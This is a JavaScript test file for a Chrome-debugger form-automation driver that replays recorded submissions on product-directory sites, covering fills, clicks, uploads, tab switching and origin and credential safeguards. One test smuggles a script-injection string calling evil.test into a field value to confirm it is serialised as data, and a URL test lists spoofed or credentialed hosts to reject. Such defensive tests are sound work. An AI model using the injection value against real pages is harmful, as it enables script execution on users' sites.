import test from 'node:test';
import assert from 'node:assert/strict';
import {BrowserDriver, isLocalServer, valueForStep, stableSemanticStep, verifyBooleanFields} from '../src/shared/browser.js';

// These are transport simulations, not a live Chrome/site acceptance test.
function fixture() {
  const commands = [],tabUpdates=[],tab={id:1,url:'https://example.test/form',status:'complete'};
  const chrome = {
    debugger: {
      async sendCommand(source, method, params) { commands.push({source,method,params});if(method==='Page.navigate'){tab.status='loading';setTimeout(()=>{tab.url=params.url;tab.status='complete';},5);}return {}; },
      async attach() {}, async detach() {}
    },
    tabs: {async get(id) {return {...tab,id};}, async create(){tab.url='about:blank';return{id:1,url:'about:blank'};},
      async update(id,patch){tabUpdates.push({id,...patch});return{id,url:'https://example.test/form'};}}
  };
  const driver = new BrowserDriver(chrome);
  driver.configure({origin:'https://example.test',steps:[]}, {tabId:1,tabIds:[1]});
  driver.ensureTab = async () => 1;
  driver.settle = async () => {};
  return {driver,commands,chrome,tabUpdates,tab};
}
const match = {context:{tabId:1},result:{visible:true,type:'text',label:'Product name'}};

test('connection only accepts an uncredentialed loopback HTTP origin', () => {
  for(const url of ['http://127.0.0.1:3000','http://localhost:8080/']) assert.equal(isLocalServer(url),true);
  for(const url of ['https://localhost:3000','http://localhost.evil:3000','http://user:secret@localhost:3000','http://localhost:3000/api','http://192.168.1.4:3000','file:///tmp']) assert.equal(isLocalServer(url),false,url);
});

test('recorded repeated navigations are dispatched repeatedly, in order', async () => {
  const {driver,commands}=fixture();
  driver.evaluate=async()=>({ready:true});
  await driver.go('https://example.test/');
  await driver.go('https://example.test/');
  assert.deepEqual(commands.filter(c=>c.method==='Page.navigate').map(c=>[c.method,c.params.url]), [
    ['Page.navigate','https://example.test/'],['Page.navigate','https://example.test/']
  ]);
});

test('a goto from about:blank waits for the committed website before completing',async()=>{
  const {driver,tab,commands}=fixture();tab.url='about:blank';
  driver.evaluate=async()=>({ready:true});
  const result=await driver.go('https://example.test/submit');
  assert.equal(tab.url,'https://example.test/submit');assert.equal(result.url,tab.url);
  assert.equal(commands.some(command=>command.method==='Page.navigate'),true);
});

test('dynamic React field IDs resolve through the saved semantic field label at runtime',()=>{
  const run={origin:'https://www.aipulse.fyi',fields:[{id:'f001',label:'App name',type:'text'}]};
  const original={op:'fill',fieldId:'f001',target:'id=_r_0_-form-item'};
  const step=stableSemanticStep(run,original);
  assert.equal(step.target,'input=App name');assert.equal(step.recordedTarget,original.target);assert.equal(original.target,'id=_r_0_-form-item');
  const boolean=stableSemanticStep({...run,fields:[{id:'freePlan',label:'Has Free Plan',type:'boolean'}]},{op:'setBoolean',fieldId:'freePlan',controlLabel:'Has Free Plan',target:'id=dynamic_checkbox'});
  assert.equal(boolean.target,'boolean=Has Free Plan');assert.equal(boolean.recordedTarget,'id=dynamic_checkbox');
});

test('Directree step 2 remains a normal click with the corrected selector in older run snapshots',()=>{
  const original={id:'s2',line:2,op:'click',target:'old-target',siteAction:'platform-google-entry',authBlockId:'auth-s3'};
  const step=stableSemanticStep({origin:'https://www.directree.io'},original);
  assert.equal(step.op,'click');
  assert.equal(step.target,'xpath=/html/body/div[2]/div/div[2]/div/div[2]/button');
  assert.equal(step.siteAction,'directree-google-entry');
  assert.equal(step.authBlockId,undefined);
  assert.equal(original.target,'old-target');
});

test('TinyLaunch continues an existing maker profile without requesting another handle',async()=>{
  const {driver}=fixture(),calls=[];
  driver.waitTarget=async target=>({context:{tabId:1},result:{target}});
  driver.find=async target=>({context:{tabId:1},result:{target}});
  driver.evaluate=async(_context,payload)=>{calls.push(payload);return payload.mode==='readValue'?{ok:true,value:'saved-maker'}:{ok:true};};
  driver.click=async(_context,target)=>{calls.push({click:target});};
  const result=await driver.execute({op:'wait',siteAction:'tiny-onboarding',target:'any=id=url||id=handle'});
  assert.equal(result.productFormVerified,true);
  assert.equal(calls.some(call=>call.mode==='fill'),false);
  assert.ok(calls.some(call=>call.mode==='readValue'&&call.target==='id=handle'));
});

test('TinyLaunch pauses for a maker handle only when onboarding has no existing value',async()=>{
  const {driver}=fixture();
  driver.waitTarget=async target=>({context:{tabId:1},result:{target}});
  driver.find=async target=>({context:{tabId:1},result:{target}});
  driver.evaluate=async()=>({ok:true,value:''});
  await assert.rejects(driver.execute({op:'wait',siteAction:'tiny-onboarding',target:'any=id=url||id=handle'}),{code:'HUMAN_REQUIRED'});
});

test('navigation outside the recording origin is rejected before dispatch', async () => {
  const {driver,commands}=fixture();
  await assert.rejects(driver.go('https://unrelated.test/'),{code:'ORIGIN_BLOCKED'});
  assert.equal(commands.length,0);
});

test('focused typing cannot enter product text into a Google authentication page', async () => {
  const {driver,commands,chrome}=fixture();
  chrome.tabs.get=async()=>({id:1,url:'https://accounts.google.com/signin'});
  await assert.rejects(driver.execute({op:'type'},'private product text',null),{code:'ORIGIN_BLOCKED'});
  assert.equal(commands.length,0);
});

test('focused typing uses trusted text input on its allowed origin', async () => {
  const {driver,commands}=fixture();
  await driver.execute({op:'type'},'Runtime data',null);
  assert.deepEqual(commands.map(c=>[c.method,c.params.text]),[['Input.insertText','Runtime data']]);
});

test('fill verifies a React-replaced URL input after reacquiring its context',async()=>{
  const {driver}=fixture();let current='',fillCalls=0,verifyCalls=0;const contexts=[];
  driver.contexts=async()=>[{tabId:1,id:9,origin:'https://example.test'}];
  driver.evaluate=async(context,payload)=>{
    contexts.push(context.id);
    if(payload.mode==='fill'){fillCalls++;current='https://tiny.example/';return{ok:true,control:'url'};}
    if(payload.mode==='verifyValue'){
      verifyCalls++;
      if(verifyCalls===2)throw Error('execution context replaced');
      return{ok:payload.type==='url'&&current==='https://tiny.example/'};
    }
    throw Error(`unexpected ${payload.mode}`);
  };
  const result=await driver.execute({op:'fill',target:'id=website'},'tiny.example',{context:{tabId:1,id:1},result:{type:'url',label:'Website'}});
  assert.equal(result.valueVerified,true);assert.equal(fillCalls,1);assert.ok(contexts.includes(9));
});

test('retrying a fill whose value already persisted does not repeat the input action',async()=>{
  const {driver}=fixture();let fillCalls=0;
  driver.evaluate=async(_context,payload)=>{
    if(payload.mode==='verifyValue')return{ok:true};
    if(payload.mode==='fill'){fillCalls++;return{ok:true};}
    throw Error(`unexpected ${payload.mode}`);
  };
  const result=await driver.execute({op:'fill',target:'id=website'},'https://tiny.example/',match);
  assert.equal(result.alreadySet,true);assert.equal(fillCalls,0);
});

test('checkbox completion reacquires a React-replaced context before accepting its state',async()=>{
  const {driver}=fixture();let observed=false,afterClick=0,clicks=0;
  driver.click=async()=>{clicks++;observed=true;};
  driver.contexts=async()=>[{tabId:1,id:2,origin:'https://example.test'}];
  driver.evaluate=async(context,payload)=>{
    assert.equal(payload.mode,'check');
    if(!observed)return{ok:true,checked:false,shouldClick:true};
    afterClick++;
    if(afterClick===1)throw Error('old React context detached');
    assert.equal(context.id,2);
    return{ok:true,checked:true,shouldClick:false};
  };
  const result=await driver.execute({op:'check',target:'id=terms'},true,{context:{tabId:1,id:1},result:{type:'checkbox'}});
  assert.equal(result.checked,true);assert.equal(afterClick,2);
  assert.equal(clicks,1);
});

test('one literal click produces one trusted press and release', async () => {
  const {driver,commands}=fixture();
  driver.point=async()=>({x:12,y:34});
  await driver.execute({op:'click',target:'id=continue'},undefined,match);
  assert.deepEqual(commands.map(c=>c.params.type),['mouseMoved','mousePressed','mouseReleased']);
  assert.equal(commands[1].params.clickCount,1);
});

test('recorded double click preserves both clicks with CDP clickCount', async () => {
  const {driver,commands}=fixture();
  driver.point=async()=>({x:12,y:34});
  await driver.execute({op:'click',clickCount:2,target:'id=continue'},undefined,match);
  assert.deepEqual(commands.map(c=>[c.params.type,c.params.clickCount]),[
    ['mouseMoved',undefined],['mousePressed',1],['mouseReleased',1],['mousePressed',2],['mouseReleased',2]
  ]);
});

test('a navigation failure after a click does not automatically repeat the click', async () => {
  const {driver,commands}=fixture();
  driver.point=async()=>({x:12,y:34});
  driver.settle=async()=>{throw new Error('Navigation was interrupted');};
  await assert.rejects(driver.execute({op:'click',target:'id=publish'},undefined,match));
  assert.equal(commands.filter(c=>c.params.type==='mousePressed').length,1);
});

test('a hidden file chooser is activated without requesting an OS file path', async () => {
  const {driver}=fixture(); const payloads=[];
  driver.evaluate=async(_c,p)=>{payloads.push(p);return{ok:true};};
  await driver.execute({op:'click',target:'id=logo'},undefined,{context:{tabId:1},result:{type:'file',visible:false}});
  assert.deepEqual(payloads,[{mode:'clickHiddenFile',target:'id=logo'}]);
});

test('runtime form data replaces a recorded sample and must persist', async () => {
  const {driver}=fixture(); const payloads=[];let filled=false;
  driver.evaluate=async(_c,p)=>{payloads.push(p);if(p.mode==='fill'){filled=true;return{ok:true};}return{ok:p.mode==='verifyValue'&&filled};};
  const result=await driver.execute({op:'fill',target:'id=name',value:'Old sample'},'New customer',match);
  assert.equal(payloads[0].mode,'verifyValue','a retry first checks whether the requested value is already present');
  assert.ok(payloads.some(p=>p.mode==='fill'&&p.value==='New customer'));
  assert.ok(payloads.filter(p=>p.mode==='verifyValue').length>=3,'the replaced DOM is re-read until its value is stable');
  assert.equal(result.valueVerified,true);
});

test('a reset field fails instead of reporting completed data entry', async () => {
  const {driver}=fixture();
  driver.evaluate=async(_c,p)=>({ok:p.mode!=='verifyValue'});
  await assert.rejects(driver.execute({op:'fill',target:'id=name'},'New name',match),{code:'VALUE_REJECTED'});
});

test('native selection keeps the recorded values even when a stale client field supplies a different choice', async () => {
  const {driver,commands}=fixture(); const payloads=[];
  driver.evaluate=async(_c,p)=>{payloads.push(p);return{ok:true};};
  const step={op:'select',target:'id=category',fieldId:'legacy-choice',value:['Recorded A','Recorded B']};
  await driver.execute(step,['Wrong A','Wrong B'],match);
  assert.deepEqual(payloads[0],{mode:'select',target:'id=category',value:['Recorded A','Recorded B']});
  assert.deepEqual(valueForStep(step,{'legacy-choice':'Wrong'}),['Recorded A','Recorded B']);
  assert.equal(commands.some(c=>c.method==='Input.dispatchKeyEvent'),false,'standalone selectOption must not send Escape');
});

test('a recorded collapsed-select click followed by selectOption sends only one Escape pair',async()=>{
  const{driver,commands}=fixture();driver.point=async()=>({x:12,y:34});
  driver.evaluate=async()=>({ok:true});
  const found={context:{tabId:1},result:{visible:true,type:'select-one',nativeSelect:true,multiple:false,selectSize:0}};
  await driver.execute({op:'click',target:'id=licenseCost'},undefined,found);
  const selection=await driver.execute({op:'select',target:'id=licenseCost',value:'Freemium'},undefined,found);
  assert.deepEqual(commands.filter(c=>c.method==='Input.dispatchKeyEvent').map(c=>[c.params.type,c.params.key]),[['keyDown','Escape'],['keyUp','Escape']]);
  assert.equal(Object.hasOwn(selection,'nativePickerClosed'),false,'selectOption did not close a picker');
});

test('native listbox and multiple-select clicks send no Escape',async()=>{
  const{driver,commands}=fixture();driver.point=async()=>({x:12,y:34});
  for(const metadata of [{type:'select-multiple',multiple:true,selectSize:0},{type:'select-one',multiple:false,selectSize:4}]){
    const result=await driver.execute({op:'click',target:'id=listbox'},undefined,{context:{tabId:1},result:{visible:true,nativeSelect:true,...metadata}});
    assert.equal(result.nativePickerClosed,false);
  }
  assert.equal(commands.filter(c=>c.params.type==='mousePressed').length,2);
  assert.equal(commands.some(c=>c.method==='Input.dispatchKeyEvent'),false);
});

test('a native select click still runs once and closes its picker without changing value',async()=>{
  const{driver,commands}=fixture();driver.point=async()=>({x:12,y:34});
  const result=await driver.execute({op:'click',target:'id=licenseCost'},undefined,{context:{tabId:1},result:{visible:true,type:'select-one',nativeSelect:true}});
  assert.equal(commands.filter(c=>c.params.type==='mousePressed').length,1);
  assert.deepEqual(commands.filter(c=>c.method==='Input.dispatchKeyEvent').map(c=>[c.params.type,c.params.key]),[['keyDown','Escape'],['keyUp','Escape']]);
  assert.equal(result.nativePickerClosed,true);
});

test('native option click uses the exact recorded option and verifies its resulting selection',async()=>{
  const{driver,commands}=fixture();const calls=[];
  driver.evaluate=async(_c,p)=>{calls.push(p);return{ok:true,selected:['Freemium']};};
  const result=await driver.execute({op:'click',target:'id=recorded-option'},undefined,{context:{tabId:1},result:{visible:true,nativeOption:true}});
  assert.equal(calls[0].mode,'clickOption');assert.equal(calls[0].target,'id=recorded-option');
  assert.equal(calls.filter(c=>c.mode==='verifyOption').length,2);
  assert.equal(result.selectionVerified,true);assert.equal(result.recordedOption,'Freemium');
  assert.equal(commands.some(c=>c.method==='Input.dispatchMouseEvent'),false);
  assert.equal(commands.some(c=>c.method==='Input.dispatchKeyEvent'),false,'native option actions must not send Escape');
  assert.equal(Object.hasOwn(result,'nativePickerClosed'),false);
});

test('ARIA option clicks report selected only when the option itself confirms it',async()=>{
  const{driver,commands}=fixture();driver.point=async()=>({x:12,y:34});
  driver.evaluate=async()=>({found:false});
  const result=await driver.execute({op:'click',target:'id=react-select-3-option-2'},undefined,{context:{tabId:1},result:{visible:true,ariaOption:true,optionLabel:'Productivity'}});
  assert.equal(commands.filter(c=>c.params.type==='mousePressed').length,1);
  assert.equal(result.selectionObserved,false);assert.equal(result.optionMenuClosed,true);
});

test('a missing wrapper after selection fails at the exact target with selection diagnostics',async()=>{
  const{driver}=fixture();driver.lastSelection={target:'id=licenseCost',label:'Freemium'};
  driver.find=async()=>({context:null,result:null});driver.humanState=async()=>null;
  await assert.rejects(driver.waitTarget('xpath=//*[@id="mainContent"]/div[2]/form/div[8]',{timeout:1}),
    error=>error.code==='TARGET_NOT_FOUND'&&error.details.lastSelectionLabel==='Freemium'&&error.details.target.includes('div[8]'));
});

test('login credentials cannot be entered into a Google tab or another allowed origin',async()=>{
  const{driver,chrome,commands}=fixture();driver.origins.add('https://accounts.google.com');
  chrome.tabs.get=async()=>({id:1,url:'https://accounts.google.com/signin'});
  await assert.rejects(driver.signIn({unambiguous:true,context:{tabId:1,origin:'https://accounts.google.com'}},'client@example.test','secret'),{code:'ORIGIN_BLOCKED'});
  assert.equal(commands.length,0);
});

test('ambiguous login forms do not cause credentials or clicks to dispatch',async()=>{
  const{driver,commands}=fixture();
  await assert.rejects(driver.signIn({unambiguous:false},'client@example.test','secret'),{code:'SIGNIN_MANUAL'});
  assert.equal(commands.length,0);
});

test('email sign-in uses a visible same-origin form and only one login click',async()=>{
  const{driver,commands}=fixture();const payloads=[];
  driver.evaluate=async(_c,p)=>{payloads.push(p);return{ok:true};};driver.point=async(_c,_t,mode,extra)=>{assert.equal(mode,'loginButton');assert.equal(extra.expectedOrigin,'https://example.test');return{x:1,y:2};};
  await driver.signIn({unambiguous:true,context:{tabId:1,origin:'https://example.test'}},'client@example.test','ephemeral');
  assert.equal(payloads[0].expectedOrigin,'https://example.test');assert.equal(payloads[0].mode,'fillLogin');
  assert.equal(commands.filter(c=>c.params.type==='mousePressed').length,1);
});

test('upload obtains real server bytes, and a replacement is explicitly unverified', async () => {
  const {driver}=fixture(); const payloads=[];
  driver.evaluate=async(_c,p)=>{
    payloads.push(p);
    return p.mode==='upload'?{ok:true,files:[{name:'customer.png',size:4}]}:{found:false,ok:false};
  };
  const fetches=[];
  const result=await driver.execute({op:'upload',target:'id=logo',value:'C:\\fakepath\\old.png'},
    {assetId:'asset-1'},match,async asset=>{fetches.push(asset.assetId);return{name:'customer.png',data:'dGVzdA==',type:'image/png'};});
  assert.deepEqual(fetches,['asset-1']);
  assert.equal(payloads[0].files[0].data,'dGVzdA==');
  assert.equal(result.uploadAssigned,true);
  assert.equal(result.uploadPersistenceVerified,false);
  assert.equal(result.inputReplaced,true);
  assert.match(result.note,/unverified/);
});

test('an upload reset on the same input fails at that exact step', async () => {
  const {driver}=fixture();
  driver.evaluate=async(_c,p)=>p.mode==='upload'?{ok:true,files:[{name:'x.png',size:1}]}:{ok:false,files:[]};
  await assert.rejects(driver.execute({op:'upload',target:'id=logo'},{assetId:'a'},match,
    async()=>({name:'x.png',type:'image/png',data:'eA=='})),{code:'UPLOAD_REJECTED'});
});

test('optional empty upload clears FileList explicitly instead of skipping the step', async () => {
  const {driver}=fixture(); const payloads=[];
  driver.evaluate=async(_c,p)=>{payloads.push(p);return{ok:true,files:[]};};
  const result=await driver.execute({op:'upload',target:'id=logo'},[],match,async()=>{throw Error('No asset expected');});
  assert.deepEqual(payloads[0].files,[]);
  assert.equal(result.uploadPersistenceVerified,true);
});

test('unsupported compiled operations fail rather than appearing to succeed', async () => {
  const {driver}=fixture();
  await assert.rejects(driver.execute({op:'invented',target:'id=x'},null,match),{code:'UNSUPPORTED_OPERATION'});
});

test('packaged DOM function is the only evaluated source; data is JSON serialized', async () => {
  const {driver,commands}=fixture();
  const attack='\"); fetch("https://evil.test"); //';
  await driver.evaluate({tabId:1,id:42},{mode:'fill',target:'id=name',value:attack});
  assert.equal(commands[0].method,'Runtime.evaluate');
  const expression=commands[0].params.expression;
  assert.ok(expression.endsWith(`)(${JSON.stringify({mode:'fill',target:'id=name',value:attack})})`));
  assert.equal(commands[0].params.contextId,42);
});

test('selectWindow tab=1 and tab=0 activate the corresponding recording-owned tabs',async()=>{
  const{driver,tabUpdates}=fixture();
  driver.onCreated({id:2,openerTabId:1,url:'https://example.test/second'});
  assert.deepEqual(driver.tabOrder,[1,2]);
  const second=await driver.execute({op:'switchTab',tabIndex:1},undefined,null);
  assert.equal(second.tabIndex,1);assert.equal(driver.currentTabId,2);
  const first=await driver.execute({op:'switchTab',tabIndex:0},undefined,null);
  assert.equal(first.selectedRecordedTab,true);assert.equal(driver.currentTabId,1);
  assert.deepEqual(tabUpdates,[{id:2,active:true},{id:1,active:true}]);
});

test('selectWindow tab=-1 selects the final recording-owned tab only',async()=>{
  const {driver,tabUpdates}=fixture();
  driver.onCreated({id:2,openerTabId:1});driver.onCreated({id:3,url:'https://example.test/unrelated'});
  const selected=await driver.switchTab(-1);
  assert.equal(selected.tabId,2);assert.equal(driver.currentTabId,2);
  assert.deepEqual(tabUpdates,[{id:2,active:true}]);
});

test('recorded React Select missing option opens exact group once with ArrowDown',async()=>{
  const {driver,commands}=fixture();
  let found=false;let opens=0;
  driver.contexts=async()=>[{tabId:1}];
  driver.find=async()=>found?{context:{tabId:1},result:{visible:true,ariaOption:true,optionLabel:'Category'}}:{context:null,result:null};
  driver.evaluate=async(_context,p)=>p.mode==='reactMenuState'?{hasInput:true,open:false}:p.mode==='reactFocus'?{focused:true}:null;
  driver.send=async(_source,method,params)=>{commands.push({method,params});if(method==='Input.dispatchKeyEvent'&&params.type==='keyUp'){opens++;found=true;}return{}};
  const result=await driver.waitTarget('xpath=//*[@id="react-select-tags-option-0"]/div/span',{timeout:2500});
  assert.equal(opens,1);assert.equal(result.result.optionLabel,'Category');
  assert.deepEqual(commands.filter(c=>c.method==='Input.dispatchKeyEvent').map(c=>c.params.key),['ArrowDown','ArrowDown']);
});

test('selectWindow never substitutes an unrelated Chrome tab',async()=>{
  const{driver,tabUpdates}=fixture();
  driver.onCreated({id:99,url:'https://example.test/unrelated'});
  assert.deepEqual(driver.tabOrder,[1]);
  await assert.rejects(driver.execute({op:'switchTab',tabIndex:1,line:12},undefined,null),
    error=>error.code==='TAB_UNAVAILABLE'&&/preceding recorded popup/.test(error.message));
  assert.equal(tabUpdates.length,0);
});

test('Directree selects only the Google tab opened by its recorded login tab',async()=>{
  const {driver,chrome}=fixture();
  const tabs=new Map([[1,{id:1,url:'https://www.directree.io/login'}],
    [2,{id:2,url:'https://accounts.google.com/v3/signin/accountchooser',openerTabId:1}],
    [3,{id:3,url:'https://accounts.google.com/v3/signin/accountchooser',openerTabId:88}]]);
  chrome.tabs.get=async id=>{if(!tabs.has(id))throw Error('Tab absent');return tabs.get(id);};
  driver.configure({origin:'https://www.directree.io',steps:[]},{tabId:1,tabIds:[1,2]});
  const result=await driver.selectAssociatedGoogleTab(1,20);
  assert.deepEqual(result,{tabId:2,parentTabId:1,associated:true,selected:true});
  assert.equal(driver.currentTabId,2);assert.equal(driver.authReturnTabId,1);
  const unrelated=new BrowserDriver(chrome);
  unrelated.configure({origin:'https://www.directree.io',steps:[]},{tabId:1,tabIds:[1,3]});
  assert.equal(await unrelated.selectAssociatedGoogleTab(1,10),null,'a Google tab opened by another page is not selected');
});

test('Directree recorded login click switches execution to its newly opened Google tab',async()=>{
  const {driver,chrome}=fixture();
  const tabs=new Map([[1,{id:1,url:'https://www.directree.io/login'}]]);
  chrome.tabs.get=async id=>{if(!tabs.has(id))throw Error('Tab absent');return tabs.get(id);};
  driver.click=async()=>{const tab={id:2,url:'https://accounts.google.com/v3/signin/accountchooser',openerTabId:1};tabs.set(2,tab);driver.onCreated(tab);};
  driver.settle=async()=>{};
  const result=await driver.execute({op:'click',siteAction:'directree-google-entry',target:'xpath=/html/body/div[2]/header/div/div/div/div/button/img'},undefined,{context:{tabId:1},result:{visible:true}});
  assert.equal(result.handledBy,'shared-google-auth');
  assert.equal(result.parentTabId,1);assert.equal(driver.currentTabId,2);assert.equal(driver.authReturnTabId,1);
});

test('closed tab slots stay closed instead of reindexing later popups',async()=>{
  const{driver,tabUpdates}=fixture();
  driver.onCreated({id:2,openerTabId:1});driver.onRemoved(2);driver.onCreated({id:3,openerTabId:1});
  assert.deepEqual(driver.tabOrder,[1,2,3]);
  await assert.rejects(driver.switchTab(1),{code:'TAB_UNAVAILABLE'});
  assert.equal(tabUpdates.length,0);
  await driver.switchTab(2);assert.deepEqual(tabUpdates,[{id:3,active:true}]);
});

test('an explicit tab selection pins subsequent target lookup to that tab',async()=>{
  const{driver}=fixture();driver.onCreated({id:2,openerTabId:1});
  await driver.switchTab(1);
  const contexts=await driver.contexts();
  assert.ok(contexts.length>0);assert.ok(contexts.every(c=>c.tabId===2));
  driver.onUpdated(1,{url:'https://example.test/background'},{id:1,url:'https://example.test/background'});
  assert.equal(driver.currentTabId,2);
});

test('resume restores original tab slots and explicit selection from the checkpoint',async()=>{
  const{driver}=fixture();
  driver.configure({origin:'https://example.test',steps:[]},{tabId:3,tabIds:[1,3],tabOrder:[1,2,3],selectedTabId:3});
  assert.deepEqual(driver.tabOrder,[1,2,3]);assert.equal(driver.selectedTabId,3);
  await assert.rejects(driver.switchTab(1),{code:'TAB_UNAVAILABLE'});
  await driver.switchTab(0);assert.equal(driver.currentTabId,1);
});

test('AI Pulse feature runner adds ten separate values, each confirmed before the next',async()=>{
  const {driver,commands}=fixture();const values=Array.from({length:10},(_,i)=>`Feature ${i+1}`),added=new Set();let pending='';
  driver.point=async()=>({x:12,y:34});driver.waitTarget=async()=>match;
  driver.evaluate=async(_c,p)=>{
    if(p.mode==='featureState')return {ok:true,added:added.has(p.value),empty:pending==='',focused:true};
    if(p.mode==='fill'){pending=p.value;return {ok:true};}
    throw Error('Unexpected mode '+p.mode);
  };
  const send=driver.send.bind(driver);driver.send=async(source,method,params)=>{const result=await send(source,method,params);if(params.key==='Enter'&&params.type==='keyDown'){added.add(pending);pending='';}return result;};
  const result=await driver.execute({op:'featureList',target:'id=features',expectedType:'text'},values,match);
  assert.equal(result.featureCount,10);assert.deepEqual([...added],values);
  assert.equal(commands.filter(c=>c.params.key==='Enter'&&c.params.type==='keyDown').length,10);
  await driver.execute({op:'featureList',target:'id=features',expectedType:'text'},values,match);
  assert.equal(commands.filter(c=>c.params.key==='Enter'&&c.params.type==='keyDown').length,10,'retry does not duplicate confirmed chips');
});
test('pricing checkbox uses requested state and does not toggle it on retry',async()=>{
  const {driver,commands}=fixture();let checked=false;const states=[];driver.point=async()=>({x:12,y:34});driver.evaluate=async(_context,payload)=>{states.push(payload);return{ok:true,checked};};
  const send=driver.send.bind(driver);driver.send=async(source,method,params)=>{const result=await send(source,method,params);if(params.type==='mouseReleased')checked=!checked;return result;};
  const found={context:{tabId:1},result:{visible:true,type:'checkbox'}};
  const step={op:'setBoolean',target:'boolean=Has Free Plan',controlLabel:'Has Free Plan',fallbackTargets:['id=_R_linpflb_-form-item','xpath=/html/body/div[2]/div[2]/form/div[5]/div/input']};
  assert.equal((await driver.execute(step,true,found)).valueVerified,true);
  assert.equal((await driver.execute(step,true,{...found,result:{...found.result,label:'React rerendered checkbox'}})).alreadySet,true);
  assert.equal(commands.filter(c=>c.params.type==='mousePressed').length,1);
  assert.ok(states.every(payload=>payload.fallbackTargets===step.fallbackTargets),'state is reread through the same fallback-aware resolver after the React rerender and retry');
});

test('AI Pulse boolean playback reconciles every saved combination after rerenders and retries',async()=>{
  const labels=['Has Free Plan','Has Free Trial'];
  const locators={
    'Has Free Plan':['id=_R_linpflb_-form-item','xpath=/html/body/div[2]/div[2]/form/div[5]/div/input'],
    'Has Free Trial':['id=_R_15inpflb_-form-item','xpath=/html/body/div[2]/div[2]/form/div[5]/div[2]/input'],
  };
  for(const initialPlan of [false,true])for(const initialTrial of [false,true])
    for(const desiredPlan of [false,true])for(const desiredTrial of [false,true]){
      const {driver,commands}=fixture();
      const checked=new Map([[labels[0],initialPlan],[labels[1],initialTrial]]);
      let activeLabel=null;
      driver.point=async(_context,target,_mode,extra)=>{
        activeLabel=target==='boolean=Has Free Plan'?labels[0]:labels[1];
        assert.deepEqual(extra.fallbackTargets,locators[activeLabel]);
        return{x:12,y:34};
      };
      driver.evaluate=async(_context,payload)=>({ok:true,checked:checked.get(payload.controlLabel)});
      const send=driver.send.bind(driver);
      driver.send=async(source,method,params)=>{
        const result=await send(source,method,params);
        if(params.type==='mouseReleased')checked.set(activeLabel,!checked.get(activeLabel));
        return result;
      };
      for(const [label,value] of [[labels[0],desiredPlan],[labels[1],desiredTrial]]){
        const step={op:'setBoolean',target:`boolean=${label}`,controlLabel:label,fallbackTargets:locators[label]};
        const found={context:{tabId:1},result:{visible:true,type:'checkbox'}};
        assert.equal((await driver.execute(step,value,found)).valueVerified,true);
        assert.equal(checked.get(label),value);
        assert.equal((await driver.execute(step,value,{...found,result:{...found.result,label:'React rerendered checkbox'}})).alreadySet,true);
        assert.equal(checked.get(label),value,'retry preserves the requested state');
      }
      assert.equal(commands.filter(command=>command.params.type==='mousePressed').length,
        Number(initialPlan!==desiredPlan)+Number(initialTrial!==desiredTrial));
    }
});

test('final AI Pulse boolean verification preserves all free plan and free trial combinations',async()=>{
  for(const freePlan of [false,true])for(const freeTrial of [false,true]){
    const labels={'Has Free Plan':freePlan,'Has Free Trial':freeTrial};
    const driver={stopCheck(){},async find(target){return{context:{tabId:1},result:{target}};},async evaluate(_context,payload){return{ok:true,checked:labels[payload.controlLabel]};}};
    const run={fields:[{id:'plan',label:'Has Free Plan',type:'boolean'},{id:'trial',label:'Has Free Trial',type:'boolean'}],
      values:{plan:freePlan,trial:freeTrial},steps:[
        {op:'setBoolean',fieldId:'plan',controlLabel:'Has Free Plan',target:'id=dynamic-plan'},
        {op:'setBoolean',fieldId:'trial',controlLabel:'Has Free Trial',target:'id=dynamic-trial'},
      ]};
    assert.deepEqual(await verifyBooleanFields(driver,run),{verified:2,missing:0,available:true});
  }
});

test('final AI Pulse boolean verification blocks completion when website state differs',async()=>{
  const driver={stopCheck(){},async find(target){return{context:{tabId:1},result:{target}};},async evaluate(_context,payload){return{ok:true,checked:payload.controlLabel==='Has Free Plan'?false:true};}};
  const run={fields:[{id:'plan',label:'Has Free Plan',type:'boolean'}],values:{plan:true},steps:[{op:'setBoolean',fieldId:'plan',controlLabel:'Has Free Plan',target:'id=dynamic-plan'}]};
  await assert.rejects(verifyBooleanFields(driver,run,{timeout:5}),{code:'VALUE_REJECTED'});
});

test('FindASaaS verifies the exact category chip and does not toggle an already selected category',async()=>{
  const {driver,commands}=fixture();
  const step={op:'click',target:'findasaas=category-option-1',siteAction:'category-option'};
  const found={context:{tabId:1},result:{...match.result,ariaOption:true,optionLabel:'Video & Screen Capture',matches:1}};
  let selected=false;driver.evaluate=async(_ctx,p)=>p.mode==='findasaasGroupState'?{ok:true,added:selected}:{};
  driver.click=async()=>{commands.push('category-click');selected=true;};
  assert.equal((await driver.execute(step,undefined,found)).selectionVerified,true);
  assert.equal((await driver.execute(step,undefined,found)).alreadySet,true);assert.deepEqual(commands,['category-click']);
});
test('FindASaaS uses each exact client tag and avoids adding an existing chip twice',async()=>{
  const {driver,commands}=fixture();const step={op:'click',target:'findasaas=tag-add',siteAction:'tag-add'};
  let added=false;driver.evaluate=async()=>({ok:true,added,empty:added,value:added?'':'Customer support'});
  driver.click=async()=>{commands.push('add');added=true;};
  assert.equal((await driver.execute(step,'Customer support',match)).valueVerified,true);
  assert.equal((await driver.execute(step,'Customer support',match)).alreadySet,true);
  assert.deepEqual(commands,['add']);
  added=false;await assert.rejects(driver.execute(step,'Different value',match),{code:'VALUE_REJECTED'});
  assert.deepEqual(commands,['add']);
});
test('FindASaaS does not allow a second save without first-save rejection evidence or with a lost category',async()=>{
  const {driver}=fixture();
  const steps=[{siteAction:'category-option'},{siteAction:'category-option'},{siteAction:'first-save'},{siteAction:'seo-open'},{siteAction:'final-save'}];
  const run={steps,values:{findasaas_tag_1:'A',findasaas_tag_2:'B',findasaas_tag_3:'C'},events:[{kind:'step_completed',index:0,details:{selectionVerified:true,recordedOption:'Category A'}},{kind:'step_completed',index:1,details:{selectionVerified:true,recordedOption:'Category B'}},{kind:'step_completed',index:2,details:{}}]};
  driver.findasaasState=async()=>({context:null,result:null});
  await assert.rejects(driver.guardFindasaas(run,steps[3]),{code:'SUBMISSION_UNCERTAIN'});
  driver.findasaasState=async p=>({context:{tabId:1},result:p.mode==='findasaasSaveState'?{ok:true,rejected:true}:{ok:true,added:true}});
  await driver.guardFindasaas(run,steps[3]);await assert.rejects(driver.guardFindasaas(run,steps[4]),{code:'SUBMISSION_UNCERTAIN'});
  run.events.push({kind:'step_completed',index:3,details:{firstSaveRejected:true}});await driver.guardFindasaas(run,steps[4]);
  driver.findasaasState=async p=>({context:{tabId:1},result:p.mode==='findasaasSaveState'?{ok:true,rejected:true}:{ok:true,added:p.value!=='Category B'}});
  await assert.rejects(driver.guardFindasaas(run,steps[4]),{code:'VALUE_REJECTED'});
});
